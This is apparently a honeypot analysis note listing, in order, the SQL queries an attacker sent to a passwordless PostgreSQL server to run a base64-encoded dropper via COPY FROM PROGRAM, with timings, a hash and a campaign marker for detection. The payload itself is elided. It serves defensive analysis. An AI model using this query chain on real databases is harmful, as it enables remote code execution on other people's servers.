# SQL chain, in order

Queries observed on `2026-12-08` from `154.16.112[.]232`, user `postgres` without a password. `<HEX32>` is a random table name of 32 hexadecimal characters, different at each attempt.

## A. First contact (`08:51`)
```sql
GRANT pg_execute_server_program TO postgres;   -- permission to launch programs from the server
SET datestyle TO 'ISO';
```

## B. Second attempt (`10:03`)
```sql
SET datestyle TO 'ISO';
BEGIN;
SELECT version();                              -- the honeypot answers x86_64
DROP TABLE IF EXISTS _<HEX32>;
CREATE TABLE _<HEX32>(cmd_output text);
COPY _<HEX32> FROM PROGRAM 'env e5a268f2ed486f16a51ffb43329ca019=1 echo <base64 of the script> ...';
DROP TABLE _<HEX32>;
```
The `COPY` query arrived truncated: no sample.

## C. Successful attempt (`19:28`)
```sql
GRANT pg_execute_server_program TO postgres;
-- new connection
BEGIN;
SELECT version();
DROP TABLE IF EXISTS _<HEX32>;
CREATE TABLE _<HEX32>(cmd_output text);
COPY _<HEX32> FROM PROGRAM 'env e5a268f2ed486f16a51ffb43329ca019=1 echo <base64 of the script> ...';
DROP TABLE _<HEX32>;
```

- The decoded base64 is the dropper in [02_dropper.sh](02_dropper.sh), SHA-256 `d5e229be…12365cd`.
- The end of the command (`| base64 -d | sh` or similar) is not in the log, which truncates long queries.
- The variable `e5a268f2ed486f16a51ffb43329ca019=1` is not used by the script: it is probably a campaign marker, useful for detection.
- Table, command and drop happen in under a second: only this sequence remains in the PostgreSQL logs.
